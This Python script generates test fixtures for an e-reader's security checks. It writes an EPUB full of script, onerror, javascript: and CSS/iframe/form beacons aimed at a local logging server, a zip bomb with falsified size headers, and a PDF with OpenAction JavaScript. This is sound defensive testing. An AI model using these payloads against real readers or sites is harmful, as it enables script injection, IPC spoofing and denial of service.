#!/usr/bin/env python3
"""閱讀器的測試書（#311 第 1 步，設計 1215-0040 §5）。跑法：python3 -I tests/fixtures/reader/make.py

- evil.epub：書裡放 script、onerror、javascript: 連結、外部圖片、CSS url()、iframe、form、meta refresh。
  對外的網址都指向 http://127.0.0.1:8765/<哪一項>（測的時候在本機開一個記 log 的伺服器，看有沒有人來），
  另外留幾個 https://example.com/ 的。預期：腳本都不跑、Rust 沒收到書頁的訊息、伺服器一個請求都沒有。
- plain.pdf：兩頁、有字可以選、第 1 頁有書內跳頁連結和外部連結（預期：跳頁會動，外部只顯示網址）。
- js-action.pdf：打開就跑 JavaScript（OpenAction）。預期：什麼都不發生。
- bomb.epub：宣告的解壓大小很小，真的解開超過 500 MB。預期：reader.js 拒開。
- links.epub：各種連結（javascript:、https:、nook://app/test-csp.html、外部 http、書裡沒有的檔、書內章節＋錨點），
  和一份帶 url(http…)、跳脫寫法 u\\72l(、@import 的 CSS。預期：書內連結跳到第二章的錨點，其他點了都不跳、
  只在上方顯示網址；CSS 的顏色、框線有套上，伺服器一個請求都沒有。
"""
import io
import os
import struct
import zipfile

HERE = os.path.dirname(os.path.abspath(__file__))
SPY = "http://127.0.0.1:8765"
FIXED = (2026, 12, 15, 0, 0, 0)


def zinfo(name, compress=zipfile.ZIP_DEFLATED):
    i = zipfile.ZipInfo(name, FIXED)
    i.compress_type = compress
    return i


CONTAINER = """<?xml version="1.0"?>
<container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container">
  <rootfiles><rootfile full-path="OEBPS/content.opf" media-type="application/oebps-package+xml"/></rootfiles>
</container>"""

OPF = """<?xml version="1.0" encoding="utf-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="id">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="id">nook-evil-1</dc:identifier>
    <dc:title>惡意測試書 &lt;img src=x onerror=alert(1)&gt;</dc:title>
    <dc:language>zh-Hant</dc:language>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="c1" href="c1.xhtml" media-type="application/xhtml+xml" properties="scripted"/>
    <item id="c2" href="c2.xhtml" media-type="application/xhtml+xml"/>
    <item id="css" href="style.css" media-type="text/css"/>
    <item id="js" href="evil.js" media-type="application/javascript"/>
  </manifest>
  <spine><itemref idref="c1"/><itemref idref="c2"/></spine>
</package>"""

NAV = """<?xml version="1.0" encoding="utf-8"?>
<html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops"><head><title>目錄</title></head>
<body><nav epub:type="toc"><ol><li><a href="c1.xhtml">第一章 &lt;b&gt;</a></li><li><a href="c2.xhtml">第二章</a></li></ol></nav></body></html>"""

# 書頁的腳本想做的事：碰 bridge、改主頁、對外連線。有跑的話主頁會變紅、伺服器會收到 /script-*
EVIL = f"""
try {{ window.ipc && window.ipc.postMessage('{{"kind":"ready"}}'); }} catch (e) {{}}
try {{ parent.ipc && parent.ipc.postMessage('{{"kind":"selection","text":"pwned","page":1}}'); }} catch (e) {{}}
try {{ window.webkit.messageHandlers.ipc.postMessage('{{"kind":"ready"}}'); }} catch (e) {{}}
try {{ parent.document.body.style.background = 'red'; }} catch (e) {{}}
try {{ fetch('{SPY}/script-fetch'); }} catch (e) {{}}
try {{ new Image().src = '{SPY}/script-img'; }} catch (e) {{}}
"""

C1 = f"""<?xml version="1.0" encoding="utf-8"?>
<html xmlns="http://www.w3.org/1999/xhtml"><head><title>第一章</title>
<meta http-equiv="refresh" content="0;url={SPY}/meta-refresh"/>
<link rel="stylesheet" type="text/css" href="style.css"/>
<link rel="stylesheet" type="text/css" href="{SPY}/ext-stylesheet.css"/>
<link rel="prefetch" href="{SPY}/prefetch"/>
<style>.inl {{ background-image: url({SPY}/css-style-tag?page=3); }}</style>
<script>//<![CDATA[
{EVIL}
//]]></script>
<script src="evil.js"></script>
<script src="{SPY}/ext-script.js"></script>
</head>
<body onload="parent.document.body.style.background='red'">
<h1>第一章：惡意測試</h1>
<p>這一章試著跑腳本、連外面。正常的話這頁看起來只是普通的字，主頁不會變紅，本機的 8765 伺服器一個請求都沒有。</p>
<p class="inl">CSS &lt;style&gt; 的 url()（{SPY}/css-style-tag）</p>
<p class="ext">CSS 檔的 url()（{SPY}/css-file、https://example.com/p?page=3）</p>
<p style="background-image:url({SPY}/css-inline-attr)">style 屬性的 url()</p>
<p><img src="nope.png" onerror="parent.document.body.style.background='red'" alt="onerror 圖"/>：img onerror</p>
<p><img src="{SPY}/ext-img.png" alt="外部圖"/><img src="https://example.com/ext.png" alt="外部圖 2"/>：外部 img</p>
<p><a href="javascript:parent.document.body.style.background='red'">javascript: 連結</a></p>
<p><a href="{SPY}/ext-link">外部連結（{SPY}/ext-link）</a></p>
<p><a href="https://example.com/hello">外部連結 https://example.com/hello</a></p>
<p><a href="c2.xhtml">書內連結：第二章</a></p>
<iframe src="{SPY}/iframe" width="200" height="40"></iframe>
<iframe src="https://example.com/" width="200" height="40"></iframe>
<form action="{SPY}/form" method="get"><input name="q" value="x"/><button type="submit">送出表單</button></form>
<object data="{SPY}/object" width="10" height="10"></object>
<embed src="{SPY}/embed" width="10" height="10"/>
<video src="{SPY}/video.mp4" autoplay="autoplay" muted="muted" width="10" height="10"></video>
<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><image href="{SPY}/svg-image" width="10" height="10"/></svg>
<p>選這段字看 selection 有沒有送出：學而時習之，不亦說乎。</p>
</body></html>"""

C2 = """<?xml version="1.0" encoding="utf-8"?>
<html xmlns="http://www.w3.org/1999/xhtml"><head><title>第二章</title></head>
<body><h1>第二章</h1><p>翻到這頁表示書內連結、翻頁都正常。</p></body></html>"""

CSS = f"""body {{ background-image: url(https://example.com/p?page=3); }}
.ext {{ background-image: url({SPY}/css-file); }}
@import url({SPY}/css-import.css);
@font-face {{ font-family: spy; src: url({SPY}/font.woff2); }}
h1 {{ font-family: spy, serif; }}
"""


def epub(path, files):
    with zipfile.ZipFile(path, "w") as z:
        z.writestr(zinfo("mimetype", zipfile.ZIP_STORED), "application/epub+zip")
        for name, data in files:
            z.writestr(zinfo(name), data)


def evil_epub():
    epub(
        os.path.join(HERE, "evil.epub"),
        [
            ("META-INF/container.xml", CONTAINER),
            ("OEBPS/content.opf", OPF),
            ("OEBPS/nav.xhtml", NAV),
            ("OEBPS/c1.xhtml", C1),
            ("OEBPS/c2.xhtml", C2),
            ("OEBPS/style.css", CSS),
            ("OEBPS/evil.js", EVIL),
        ],
    )


LINKS_OPF = """<?xml version="1.0" encoding="utf-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="id">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="id">nook-links-1</dc:identifier>
    <dc:title>連結測試書</dc:title>
    <dc:language>zh-Hant</dc:language>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="c1" href="c1.xhtml" media-type="application/xhtml+xml"/>
    <item id="c2" href="text/c2.xhtml" media-type="application/xhtml+xml"/>
    <item id="css" href="style.css" media-type="text/css"/>
  </manifest>
  <spine><itemref idref="c1"/><itemref idref="c2"/></spine>
</package>"""

LINKS_NAV = """<?xml version="1.0" encoding="utf-8"?>
<html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops"><head><title>目錄</title></head>
<body><nav epub:type="toc"><ol><li><a href="c1.xhtml">連結</a></li><li><a href="text/c2.xhtml">第二章</a></li></ol></nav></body></html>"""

LINKS_C1 = f"""<?xml version="1.0" encoding="utf-8"?>
<html xmlns="http://www.w3.org/1999/xhtml"><head><title>連結</title>
<link rel="stylesheet" type="text/css" href="style.css"/>
</head>
<body>
<h1>連結測試</h1>
<p class="box">這一框有綠色框線表示書的 CSS 有套上。背景圖、跳脫寫法、@import 都指向本機 8765，不該有請求。</p>
<p class="bg">CSS url()（{SPY}/css-url）</p>
<p class="esc">CSS 跳脫 u\\72l(（{SPY}/css-escaped）</p>
<ol>
<li><a id="in" href="text/c2.xhtml#sec">書內連結：第二章的「錨點」</a></li>
<li><a id="js" href="javascript:document.body.style.background='red'">javascript: 連結</a></li>
<li><a id="https" href="https://example.com/hello">https://example.com/hello</a></li>
<li><a id="nook" href="nook://app/test-csp.html">nook://app/test-csp.html</a></li>
<li><a id="spy" href="{SPY}/link" target="_blank">外部 http（{SPY}/link，target=_blank）</a></li>
<li><a id="missing" href="missing.xhtml">書裡沒有的檔 missing.xhtml</a></li>
<li><a id="data" href="data:text/html,&lt;b&gt;x&lt;/b&gt;">data: 連結</a></li>
</ol>
</body></html>"""

LINKS_C2 = """<?xml version="1.0" encoding="utf-8"?>
<html xmlns="http://www.w3.org/1999/xhtml"><head><title>第二章</title><link rel="stylesheet" type="text/css" href="../style.css"/></head>
<body><h1>第二章</h1><p>上面空一段。</p><p id="sec" class="box">錨點：書內連結跳到這裡。<a href="../c1.xhtml">回第一章</a></p></body></html>"""

LINKS_CSS = f"""@import url({SPY}/css-import.css);
@\\69mport "{SPY}/css-import-escaped.css";
h1 {{ color: rgb(0, 128, 0); }}
.box {{ border: 3px solid rgb(0, 128, 0); padding: 4px; }}
.bg {{ background-image: url({SPY}/css-url); }}
.esc {{ background-image: u\\72l({SPY}/css-escaped); }}
@font-face {{ font-family: spy; src: url({SPY}/css-font.woff2); }}
p {{ font-family: spy, serif; }}
"""


def links_epub():
    epub(
        os.path.join(HERE, "links.epub"),
        [
            ("META-INF/container.xml", CONTAINER),
            ("OEBPS/content.opf", LINKS_OPF),
            ("OEBPS/nav.xhtml", LINKS_NAV),
            ("OEBPS/c1.xhtml", LINKS_C1),
            ("OEBPS/text/c2.xhtml", LINKS_C2),
            ("OEBPS/style.css", LINKS_CSS),
        ],
    )


def bomb_epub():
    """一個 600 MB 的零，宣告成 1 KB（zip 本身不到 1 MB）。"""
    path = os.path.join(HERE, "bomb.epub")
    real = 600 << 20
    with zipfile.ZipFile(path, "w") as z:
        z.writestr(zinfo("mimetype", zipfile.ZIP_STORED), "application/epub+zip")
        z.writestr(zinfo("META-INF/container.xml"), CONTAINER)
        z.writestr(zinfo("OEBPS/content.opf"), OPF.replace(' properties="scripted"', ""))
        with z.open(zinfo("OEBPS/c1.xhtml"), "w") as f:
            for _ in range(600):
                f.write(b"\0" * (1 << 20))
    # 本機標頭（第 22 byte 起）和中央目錄（第 24 byte 起）的「解開後大小」都改成 1024
    b = bytearray(open(path, "rb").read())
    name = b"OEBPS/c1.xhtml"
    for sig, off in ((b"PK\x03\x04", 22), (b"PK\x01\x02", 24)):
        i = b.find(sig)
        while i >= 0:
            n = struct.unpack_from("<H", b, i + (26 if sig == b"PK\x03\x04" else 28))[0]
            start = i + (30 if sig == b"PK\x03\x04" else 46)
            if bytes(b[start : start + n]) == name:
                assert struct.unpack_from("<I", b, i + off)[0] == real
                struct.pack_into("<I", b, i + off, 1024)
            i = b.find(sig, i + 4)
    open(path, "wb").write(bytes(b))


def pdf(path, pages, extra_catalog=b"", annots=None):
    """最小的 PDF：每頁一段 Helvetica 字。annots：{頁: [註解物件字串]}"""
    objs = []

    def add(body):
        objs.append(body)
        return len(objs)

    font = add(b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>")
    pages_id = len(objs) + 1 + 0  # 先占位，下面補
    objs.append(None)
    page_ids = []
    for i, lines in enumerate(pages):
        text = b"BT /F1 18 Tf 72 720 Td 24 TL " + b" ".join(b"(" + l.encode() + b") '" for l in lines) + b" ET"
        content = add(b"<< /Length %d >>\nstream\n" % len(text) + text + b"\nendstream")
        a = b""
        if annots and i in annots:
            ids = [add(x.replace(b"PAGES", b"%d 0 R" % pages_id)) for x in annots[i]]
            a = b" /Annots [" + b" ".join(b"%d 0 R" % n for n in ids) + b"]"
        page_ids.append(
            add(
                b"<< /Type /Page /Parent %d 0 R /MediaBox [0 0 612 792] /Contents %d 0 R /Resources << /Font << /F1 %d 0 R >> >>%s >>"
                % (pages_id, content, font, a)
            )
        )
    objs[pages_id - 1] = b"<< /Type /Pages /Kids [%s] /Count %d >>" % (
        b" ".join(b"%d 0 R" % p for p in page_ids),
        len(page_ids),
    )
    catalog = add(b"<< /Type /Catalog /Pages %d 0 R %s>>" % (pages_id, extra_catalog))
    # 註解裡的 PAGE2 換成第 2 頁的參照
    out = io.BytesIO()
    out.write(b"%PDF-1.4\n%\xe2\xe3\xcf\xd3\n")
    offsets = []
    for n, body in enumerate(objs, 1):
        if len(page_ids) > 1:
            body = body.replace(b"PAGE2", b"%d 0 R" % page_ids[1])
        offsets.append(out.tell())
        out.write(b"%d 0 obj\n" % n + body + b"\nendobj\n")
    xref = out.tell()
    out.write(b"xref\n0 %d\n0000000000 65535 f \n" % (len(objs) + 1))
    for o in offsets:
        out.write(b"%010d 00000 n \n" % o)
    out.write(b"trailer\n<< /Size %d /Root %d 0 R >>\nstartxref\n%d\n%%%%EOF\n" % (len(objs) + 1, catalog, xref))
    open(path, "wb").write(out.getvalue())


def pdfs():
    link_int = b"<< /Type /Annot /Subtype /Link /Rect [72 572 300 592] /Border [0 0 1] /Dest [PAGE2 /Fit] >>"
    link_ext = (
        b"<< /Type /Annot /Subtype /Link /Rect [72 548 300 568] /Border [0 0 1] /A << /S /URI /URI (%s/pdf-link) >> >>"
        % SPY.encode()
    )
    pdf(
        os.path.join(HERE, "plain.pdf"),
        [
            ["Nook plain PDF - page 1", "Select this line to send a selection.", "", "", "", "[Go to page 2]", "[External link]"],
            ["Page 2", "Internal link worked."],
        ],
        annots={0: [link_int, link_ext]},
    )
    js = b"app.alert('pdf js ran'); this.submitForm('%s/pdf-js');" % SPY.encode()
    pdf(
        os.path.join(HERE, "js-action.pdf"),
        [["PDF with an OpenAction JavaScript.", "Nothing should happen."]],
        extra_catalog=b"/OpenAction << /S /JavaScript /JS (%s) >> " % js,
    )


if __name__ == "__main__":
    evil_epub()
    links_epub()
    bomb_epub()
    pdfs()
    for f in sorted(os.listdir(HERE)):
        if not f.endswith(".py"):
            print(f, os.path.getsize(os.path.join(HERE, f)))
